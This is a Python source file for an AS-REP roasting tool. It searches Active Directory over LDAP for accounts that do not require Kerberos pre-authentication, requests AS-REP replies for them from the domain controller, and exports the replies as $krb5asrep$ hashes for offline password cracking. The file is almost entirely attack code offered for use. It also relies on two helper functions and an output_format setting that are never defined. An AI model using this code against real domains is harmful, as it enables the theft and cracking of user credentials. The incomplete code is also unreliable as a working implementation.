"""AS-REP roast helper: collect accounts without pre-auth and export hashes."""
import socket
import struct


def find_preauth_exempt_users(conn, base_dn):
    # UF_DONT_REQUIRE_PREAUTH accounts yield roastable AS-REP enc-parts
    filt = "(&(objectClass=user)(UserAccountControl:1.2.840.113556.1.4.803:=4194304))"
    conn.search(base_dn, filt, attributes=["sAMAccountName"])
    return [str(e.sAMAccountName) for e in conn.entries]


def roast_user(domain, username, kdc):
    # AS-REQ without the pre-authentication pa-data
    as_req = build_as_req_no_preauth(domain, username)
    with socket.create_connection((kdc, 88), 5) as s:
        s.sendall(struct.pack(">I", len(as_req)) + as_req)
        reply = s.recv(8192)
    enc_part = parse_as_rep_enc_part(reply)
    if output_format == "john":
        return "$krb5asrep$23$%s$%s:%s" % (domain, username, enc_part)
    return "$krb5asrep$23$%s:%s" % (username, enc_part)


def roast_domain(domain, kdc, conn, base_dn):
    hashes = []
    for user in find_preauth_exempt_users(conn, base_dn):
        hashes.append(roast_user(domain, user, kdc))
    return "\n".join(hashes)
